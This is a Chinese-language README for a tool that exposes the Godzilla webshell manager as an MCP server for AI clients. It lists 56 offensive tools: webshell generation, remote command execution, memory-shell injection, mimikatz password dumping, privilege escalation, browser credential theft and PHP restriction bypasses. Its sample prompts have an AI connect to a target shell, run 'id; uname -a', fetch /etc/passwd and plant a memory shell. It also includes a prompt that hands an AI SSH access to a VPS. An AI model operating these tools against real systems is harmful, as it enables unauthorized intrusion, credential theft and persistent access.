# Godzilla-MCP Headless · 哥斯拉 MCP 无头版

[![build](https://github.com/Ch1ngg/Godzilla-MCP-Headless/actions/workflows/build.yml/badge.svg)](https://github.com/Ch1ngg/Godzilla-MCP-Headless/actions/workflows/build.yml)

把 [hkdonline/Godzilla-MCP](https://github.com/hkdonline/Godzilla-MCP)（上游改版自 [cns1rius/godzilla-mcp](https://github.com/cns1rius/godzilla-mcp)）改造成**无需启动哥斯拉 GUI 即可运行**的 MCP 服务器。

- 🔌 **两种传输**：`stdio`（Claude Desktop / Claude Code / Cursor 直接拉起，零端口）与 `HTTP/SSE`（常驻服务，任意 MCP 客户端可接入）
- 🗂 **直连你的哥斯拉数据**：与哥斯拉共用同一个 `data.db`，已保存的 Webshell 直接可用
- 🧩 **同一份 JAR 双形态**：也可以放进哥斯拉 `shells/plugins/java/` 当插件用（菜单照常）
- 🛠 **56 个工具**：会话 / 文件 / 大文件传输 / 命令与代码 / 虚拟终端 / 内存马 / 端口扫描 / 数据库 / PHP 专属 / Windows 与 .NET / 插件库管理 / 马生成
- ✅ 全链路实测：Java（Tomcat）、PHP 8.5 / 7.4、FastCGI-FPM 三类靶机（命令 / 代码 / 虚拟终端 / 压缩 / 端口扫描 / FPM RCE / disable_functions 绕过）

> 仅把自有 `godzilla.jar` 当类库使用，**不需要、也不会启动哥斯拉主程序**。

---

## 功能一览（56 个工具）

| 类别 | 工具 |
|---|---|
| 会话管理 | `list_shells` `add_shell` `connect_shell`（免保存直连）`disconnect_shell` `list_sessions` `test_connection` `remove_shell` |
| 生成/配置 | `generate_shell`（JSP/PHP/C#/ASP 全系马，14 种 cryption）`get_env_config` |
| 系统信息 | `get_basics_info` `current_user` `process_list` `network_info` `screenshot` |
| 命令/代码 | `exec_command` `exec_code`（PHP/ASP 代码执行）`real_cmd`（虚拟终端，PHP/Java/C#）|
| 文件操作 | `list_files` `read_file` `write_file` `upload_file` `download_file` `delete_file` `copy_file` `move_file` `new_file` `new_dir` `list_root` `file_size` `file_remote_down` `big_file_upload` |
| 数据库 | `exec_sql` `list_databases` `enum_database_conn` |
| 高级能力 | `port_scan`（Java/PHP/C#）`memory_shell_inject` `memory_shell_list` `memory_shell_unload` `filter_shell_add` `filter_shell_list` `filter_shell_remove` `zip`（压缩/解压，Java/PHP/C#）|
| PHP 专属 | `php_ps`（免命令进程列表）`php_webshell_scan`（Webshell 扫描）`php_bypass_open_basedir` `php_bypass_disable_functions`（mem/env/fpm/amc 四方式）`php_attack_fpm`（FastCGI 直打 FPM）|
| Windows / .NET | `mimikatz`（内存加载抓密码）`petit_potam` `shellcode_load` `windows_privesc`（bad/sweet/efs/lemon 提权四件套）`sharp_web`（浏览器凭据）`csharp_memory_shell`（C# 内存马）|
| 哥斯拉库管理 | `plugin_list` `plugin_add` `plugin_remove` |

协议：MCP `2024-11-05`（JSON-RPC 2.0），端点 `/mcp`（HTTP 模式）或 stdio。

---

## 下载

- **方式一（推荐）**：前往 [Releases](https://github.com/Ch1ngg/Godzilla-MCP-Headless/releases) 下载 `godzilla-mcp-<版本>.jar` —— 由 GitHub Actions 在打 tag 时**自动构建发布**，无需本地编译。
- **方式二**：Fork 本仓库，推送到 `main` 后从 Actions 的 Artifacts 下载最新构建。
- **方式三**：自行构建（见「构建」）。

## 依赖

| 依赖 | 说明 |
|---|---|
| JDK 8+ | 运行与构建（JDK 8 / 11 / 17 实测可运行）|
| `godzilla.jar` | **运行时**需要，从你自己的哥斯拉安装目录获取（仅作类库）|
| 构建依赖 | 编译用 [Maven Central](https://central.sonatype.com/artifact/io.github.beichendream/godzilla) 的 `io.github.beichendream:godzilla:4.01`，**无需手工放置任何 jar** |

---

## 安装 & 使用

### 0. 获取

```bash
git clone https://github.com/Ch1ngg/Godzilla-MCP-Headless.git
cd Godzilla-MCP-Headless
# 从 Releases 下载 godzilla-mcp-<版本>.jar，放到仓库根目录（或任意位置并设置 MCP_JAR）
```

准备 `godzilla.jar`：放在任意目录，通过 `GZ_HOME` 指向（脚本自动探测 `./godzilla` → `~/Godzilla` → 当前目录）。

### AI 一句话远程安装插件模板

把下面这段发给具备终端工具的 AI，替换方括号内容即可（仅远程登记插件，不配置或启动 MCP 服务）：

> 请使用 [SSH 私钥路径或现有 SSH 配置] 通过 SSH 连接 [远程用户@VPS地址:端口]，在远程 [Ubuntu/Debian] 系统上执行 `git clone https://github.com/Ch1ngg/Godzilla-MCP-Headless.git [远程安装目录]`，再从该仓库 Release 下载或按 README 构建 Godzilla-MCP-Headless JAR 并放到 [远程插件绝对路径]，使用仓库中的 `scripts/plugin.py` 或直接通过 sqlite3 将该 JAR 的绝对路径写入 [远程 data.db 绝对路径] 的 `plugin` 表，最后查询远程数据库确认登记成功并汇报结果；不要启动 JVM 或哥斯拉 GUI，不要安装 xvfb，也不要擅自重启远程哥斯拉或 MCP 进程。

### 1. stdio 模式（推荐：Claude Desktop / Claude Code / Cursor）

客户端拉起进程、走标准输入输出：无需端口、无需常驻服务。

**Claude Desktop**（`claude_desktop_config.json`）：

```json
{
  "mcpServers": {
    "godzilla": {
      "command": "/绝对路径/Godzilla-MCP-Headless/scripts/run-stdio.sh",
      "env": { "GZ_HOME": "/你的哥斯拉目录（含 godzilla.jar 与 data.db）" }
    }
  }
}
```

**Claude Code**：

```bash
claude mcp add godzilla /绝对路径/Godzilla-MCP-Headless/scripts/run-stdio.sh
```

> Windows（cmd）：command 换成 `C:\...\Godzilla-MCP-Headless\scripts\run-stdio.bat`（写进 JSON 时反斜杠需双写 `\\`）。
> `godzilla.jar` / `data.db` 就在 `~/Godzilla` 时，连 `env` 都不用配。

### 2. HTTP 模式（常驻 / 远程接入）

```bash
./scripts/run-http.sh                  # 默认 http://127.0.0.1:5566/mcp
./scripts/run-http.sh 8899 0.0.0.0     # 自定义端口 / 绑定地址
# Windows（cmd）: scripts\run-http.bat 8899 0.0.0.0
```

客户端（url 型）：

```json
{ "mcpServers": { "godzilla": { "url": "http://127.0.0.1:5566/mcp" } } }
```

> ⚠️ HTTP 模式无鉴权（沿袭上游设计），默认绑定 `127.0.0.1`；对外部署请自行加防火墙或反代鉴权。

### 3. 放回哥斯拉当插件（可选）

把 `godzilla-mcp-<版本>.jar` 放进哥斯拉 `shells/plugins/java/`，重启哥斯拉，顶部菜单启动即可。同一份 JAR 自动识别两种运行形态。

---

## 无图形界面（VPS）安装插件

哥斯拉把插件登记在 `data.db` 的 `plugin` 表（存的是 jar 的**绝对路径**文本）。无 GUI 环境三种方式任选：

**方式 A：MCP 工具**（服务已连通时，让 AI 直接管理）

```
plugin_list                       # 查看已注册插件
plugin_add     /opt/gz/plugins/MyPlugin.jar
plugin_remove  /opt/gz/plugins/MyPlugin.jar
```

**方式 B：自带脚本**（无需 JVM / 无需显示，纯 Python 标准库）

```bash
python3 scripts/plugin.py list
python3 scripts/plugin.py add    /opt/gz/plugins/MyPlugin.jar
python3 scripts/plugin.py remove /opt/gz/plugins/MyPlugin.jar
# --db 可指定 data.db 路径；默认探测 $GZ_HOME / $MCP_WORKDIR / ./ / ~/Godzilla
```

**方式 C：sqlite3 直接写库**（零依赖）

```bash
cd /opt/gz                                       # 与 data.db 同目录
sqlite3 data.db "INSERT OR IGNORE INTO plugin(pluginJarFile) VALUES ('/opt/gz/plugins/MyPlugin.jar');"
sqlite3 data.db "SELECT * FROM plugin;"
sqlite3 data.db "DELETE FROM plugin WHERE pluginJarFile='/opt/gz/plugins/MyPlugin.jar';"
```

> 注意：始终使用**绝对路径**（相对路径按哥斯拉进程工作目录解析）；目标 jar 不存在时哥斯拉会静默跳过（日志 `no found`）；修改后重启哥斯拉生效。
> 这里仅指**向 `data.db` 登记插件 JAR**：B/C 不启动 JVM，完全不需要图形界面或 `xvfb`；A 依赖已经运行的 MCP 服务，因此仍受下述 MCP 运行环境要求约束。

---

## 使用示例

对话式指令（AI 自动调用对应工具）：

```
连接 http://target/shell.jsp，密码 pass123，密钥 0123456789abcdef
在目标上执行 /bin/sh -c "id; uname -a"
把 /etc/passwd 下载到本地 /tmp/passwd
扫描 127.0.0.1 的 22,80,8080 端口
在目标注入内存马 /favicon.ico，密码 mem123，密钥 memkey123456
```

**生成哥斯拉马**：

```json
{ "name": "generate_shell", "arguments": {
    "cryption": "JAVA_AES_BASE64", "password": "pass123", "secretKey": "0123456789abcdef",
    "outputPath": "/tmp/shell.jsp" } }
```

生成后上传到目标，用同组「密码/密钥」+ 对应 payload/cryption 连接（JSP:`JavaDynamicPayload`+`JAVA_AES_BASE64`；PHP:`PhpDynamicPayload`+`PHP_XOR_BASE64`）。
密钥在生成时按哥斯拉规则自动派生 `md5(secretKey)[0:16]`。

支持的完整矩阵（与哥斯拉核心生成器逐字节一致）：
`JAVA_AES_BASE64/RAW`（suffix: jsp/jspx）、`PHP_XOR_BASE64/RAW`、`PHP_EVAL_XOR_BASE64`、`CSHAP_AES_BASE64/RAW`（suffix: aspx/asmx/ashx）、`CSHAP_ASMX_AES_BASE64`、`CSHAP_EVAL_AES_BASE64`、`ASP_XOR_BASE64/RAW`、`ASP_BASE64/RAW`、`ASP_EVAL_BASE64`。

### 原生连接配置（add_shell / connect_shell）

两个工具都支持原生添加 Shell 表单的编码、请求、代理、备注和分组字段。`add_shell` 总是保存；`connect_shell` 仅在 `save=true` 时保存。SOCKS5 代理示例：

```json
{ "name": "connect_shell", "arguments": {
    "url": "http://target/shell.php", "password": "pass123", "secretKey": "0123456789abcdef",
    "payload": "PhpDynamicPayload", "cryption": "PHP_XOR_BASE64",
    "encoding": "UTF-8", "headers": "User-Agent: Mozilla/5.0\nX-Custom: value",
    "reqLeft": "", "reqRight": "", "connTimeout": 60000, "readTimeout": 60000,
    "proxyType": "SOCKS", "proxyHost": "127.0.0.1", "proxyPort": 1080,
    "remark": "内网 PHP", "groupId": "intranet", "save": true } }
```

| 可选参数 | 原生含义 / 默认值 |
|---|---|
| `encoding` | `UTF-8`；完整候选由 `get_env_config` 返回 |
| `headers` | 自定义请求头，每行一个 `Header: value` |
| `reqLeft` / `reqRight` | 请求体左右追加数据，默认空 |
| `connTimeout` / `readTimeout` | 连接/读取超时，毫秒，默认 `60000` |
| `proxyType` | `NO_PROXY`（默认）/ `HTTP` / `SOCKS` / `GLOBAL_PROXY`；SOCKS5 填 `SOCKS` |
| `proxyHost` / `proxyPort` | 代理地址，默认 `127.0.0.1:8888` |
| `remark` | 数据库备注 |
| `groupId` | 保存后的原生分组 ID |

这些配置同时进入会话配置缓存，PHP 会话失效后的自动重建不会退回直连或 `UTF-8`；从数据库加载的连接也保留全部原生字段。`list_sessions` 显示当前编码与代理，`get_env_config` 返回编码和代理候选。

### 注意事项

- **PHP 会话自动恢复**：目标工具每次调用前通过 `Payload.test()` 探活；PHP 会话过期、回包为空或连接失效时，使用已缓存凭据或数据库配置原位重建，无需删除 `GodzillaCache`。探活只用于执行前检查，不会在空回包后盲目重放业务命令。`real_cmd` 的远程终端仍绑定原 PHP 会话，过期后需重新 `start`。
- **Base64 返回**：`exec_command`、`list_files`、`process_list`、`network_info` 的文本结果需要 Base64 解码；`read_file` 面向二进制内容，同样返回 Base64。
- **数据库**：`exec_sql` / `list_databases` 使用原生类型 `mysql/sqlserver/oracle/postgresql/sqlite`；`execType` 为 `select/update`，`dbName` 映射 `currentDb`，`dbCharset` 默认 `UTF-8`。`list_databases` 的 `dbType/host/port/username` 均为必填，SQLite 端口可传 `0`。
- **文件编码与大文件**：`write_file` 支持可选 `encoding`；大文件按原生 1 MiB 分块和逐块异常重试处理，短块、空响应或非精确 `ok` 不会报告成功。
- **exec_command（Java 载荷）**：单进程 + 参数拆分语义，复合命令需包一层 shell：`/bin/sh -c "id; echo OK"`；PHP 载荷可直接 `;` 串联。
- **exec_code（PHP / ASP 载荷）**：PHP 依赖目标 `output_buffering > 0`（主流发行版默认 4096；PHP-CLI 内置服务器需 `-d output_buffering=4096`）。代码输出和数据库配置枚举均按 Shell 连接编码解码。
- **内存马**：Java 用 `memory_shell_inject`（支持 `AES_BASE64/AES_RAW/Behinder/Cknife/ReGeorg`），注入后可用同密码/密钥以 `JAVA_AES_BASE64` 连接；Servlet 型用 `memory_shell_list/unload` 管理，Filter 型用 `filter_shell_*` 管理；C#/.NET（IIS）用 `csharp_memory_shell`。
- **real_cmd（虚拟终端）**：每个目标最多一个活动会话，后台每 1000ms 保活并缓冲输出，`read` 只消费本地缓冲，终止后的最终输出会保留到读取。目标需要支持并发请求（Apache / PHP-FPM / 多 worker php -S）；单进程 php -S 会被长挂终端请求独占（上游插件机制如此）。远端 PHP 会话本身过期后需重新 `start`。
- **断开与删除**：`disconnect_shell` / `remove_shell` 会调用原生 `Payload.close()`，同时结束本地 `real_cmd` 保活线程。

---

## 环境变量

| 变量 | 作用 | 默认 |
|---|---|---|
| `GZ_HOME` | godzilla.jar 所在目录 | 自动探测 `./godzilla` → `~/Godzilla` → 当前目录 |
| `MCP_WORKDIR` | data.db 工作目录（决定使用哪个数据库）| 同 `GZ_HOME` |
| `MCP_JAR` | 插件 JAR 路径 | 自动查找 `dist/`、仓库根、`target/`、脚本同级 |
| `JAVA` | java 可执行文件 | `java` |
| `MCP_PORT` / `MCP_HOST` | HTTP 模式端口 / 绑定地址 | `5566` / `127.0.0.1` |

---

## 工作原理（为什么不用启动哥斯拉）

插件真正依赖 `godzilla.jar` 的只有三块能力：`core.Db`（读写 data.db）、`core.shell.ShellEntity` + `core.imp.Payload`（Webshell 通信协议）、HTTP 服务。无头启动器（`GodzillaMcpHeadlessBootstrap`）做三件事：

1. 设置 `godzilla.mcp.headless=true` → 跳过 GUI 菜单注册（放回哥斯拉运行时该标志不存在，菜单照常注册）；
2. 调用 `ApplicationContext.init()` 扫描 payload / cryption 注册表（哥斯拉 GUI 启动时会做，无头环境需手动补齐，否则会 NPE）；
3. 启动 MCP 服务（stdio 或 HTTP）。

注意：`data.db` 是 SQLite 相对路径（`jdbc:sqlite:data.db`），**工作目录决定用哪个数据库** —— 脚本会自动切换到 `MCP_WORKDIR`。

---

## 构建

### GitHub Actions（默认，推荐）

推送到 `main` / PR 自动构建；打 `v*` tag 自动创建 Release 并附带本 jar。工作流：`.github/workflows/build.yml`。

### 本地构建（可选）

```bash
mvn -q package          # 依赖来自 Maven Central，无需手工准备 lib/
# 产物: target/godzilla-mcp-<version>.jar
```

无 Maven 环境（可选，需本机有 godzilla.jar）：`./scripts/build.sh`（GZ_HOME 或 `lib/godzilla.jar`）。

---

## 自测（可选）

```bash
# 无 PHP 依赖：模拟 PHP 会话失效，验证同进程自动重连且命令不重复执行
python3 test/session_reconnect_test.py

# 无 PHP 依赖：真实 SOCKS5 转发、GBK、请求配置持久化及重连配置保持
python3 test/shell_config_test.py

# 无 PHP 依赖：共享语义、数据库/PHP 协议、大文件和 real_cmd 保活回归
python3 test/shared_regression_test.py
python3 test/native_protocol_test.py
python3 test/big_file_test.py
python3 test/real_cmd_test.py

# 真实目标全链路冒烟
python3 test/smoke_test.py "http://127.0.0.1:18080/gz/shell.jsp" "pass123" "0123456789abcdef"
```

快速搭本地靶场（Docker + Tomcat）：

```bash
mkdir -p lab
# 用 generate_shell 生成 lab/shell.jsp（密码 pass123 / 密钥 0123456789abcdef）
docker run -d --name gz-lab -p 127.0.0.1:18080:8080 \
  -v "$PWD/lab:/usr/local/tomcat/webapps/gz" tomcat:9.0-jdk8-temurin
python3 test/smoke_test.py "http://127.0.0.1:18080/gz/shell.jsp" "pass123" "0123456789abcdef"
```

---

## 变更记录（摘要）

- **v1.4.1**：补齐原生 Shell 编码/请求/代理/分组配置及重连保持；修复 PHP 会话自动恢复、数据库参数、大文件完整性、real_cmd 后台保活、God Mode、业务重放和 PHP/C# 原生调用语义；新增六项无 PHP 依赖协议回归。
- **v1.4.0**：工具集 50 → 56，Windows/.NET 补全（`mimikatz` / `petit_potam` / `shellcode_load` / `windows_privesc` / `sharp_web` / `csharp_memory_shell`）；`zip` / `port_scan` / `real_cmd` 增加 C# 载荷分支；新增 Windows 启动脚本（`run-http.bat` / `run-stdio.bat`）。
- **v1.3.0**：工具集 44 → 50，`real_cmd` 虚拟终端（PHP/Java/C#）与 5 个 PHP 专属工具（`php_ps` / `php_webshell_scan` / `php_bypass_open_basedir` / `php_bypass_disable_functions` / `php_attack_fpm`）；会话凭据原位重建与错误可读性修复。
- **v1.2.2**：修复 HTTP 模式未初始化核心注册表（连接类工具不可用）；启动日志如实显示绑定地址；macOS 默认隐藏 Dock 图标。
- **v1.2.1**：`generate_shell` 全系生成（14 种 cryption，与核心生成器逐字节一致）；`get_env_config` 实时读取注册表。
- **v1.2.0**：工具集 10 → 44（会话/文件/大文件/内存马/端口扫描/插件库管理等）；改用 Maven Central 编译依赖；CI 自动构建与发布；新增 `scripts/plugin.py`（VPS 插件管理）。
- **v1.1.0**：无头启动器 + stdio 传输；`generate_shell`；修复 `ApplicationContext` 未初始化 NPE、`util.Log` 污染 stdio、密钥派生、`read_file` 接口。

完整记录见 [CHANGELOG.md](CHANGELOG.md)。

## 常见问题

**Q：一定要安装哥斯拉吗？** 不需要。只需要它的 `godzilla.jar` 与你的 `data.db` 两个文件。

**Q：stdio 模式的进程"退出"了？** stdio 服务器跟随客户端生命周期，属正常设计；需要常驻请用 HTTP 模式。

**Q：Linux VPS 必须安装 `xvfb` 吗？** 只用上面的 B/C 方式登记插件时不需要；运行 MCP 或哥斯拉核心时，无 `DISPLAY` 的 Linux 需要 `xvfb`，因为 `ApplicationContext` 类加载时会通过 AWT `Toolkit.getScreenSize()` 读取屏幕尺寸。安装后（Debian/Ubuntu：`apt install xvfb`），启动脚本会在无 `DISPLAY` 时自动使用 `xvfb-run`；这不是启动哥斯拉 GUI。

**Q：macOS 下跑 stdio/HTTP 会闪出 java 的 Dock 图标？** 哥斯拉核心初始化会读取屏幕尺寸并触发 AWT 注册（不是启动 GUI）；v1.2.2 起启动脚本在 macOS 默认附加 `-Dapple.awt.UIElement=true`，Dock 图标不再出现且功能不受影响；自定义 JVM 参数可用 `JAVA_OPTS` 环境变量。

**Q：会和哥斯拉 GUI 冲突吗？** 可共用同一个 `data.db`（读互不影响）；避免两边同时写入（如同时 `add_shell`）。

**Q：exec_code 报 "no load"？** 目标 PHP 需要 `output_buffering > 0`（发行版默认满足；CLI 内置服务器用 `-d output_buffering=4096` 启动）。

## 致谢

- [BeichenDream/Godzilla](https://github.com/BeichenDream/Godzilla) — 哥斯拉本体
- [cns1rius/godzilla-mcp](https://github.com/cns1rius/godzilla-mcp) — MCP 插件原始版本
- [hkdonline/Godzilla-MCP](https://github.com/hkdonline/Godzilla-MCP) — 本项目的直接上游
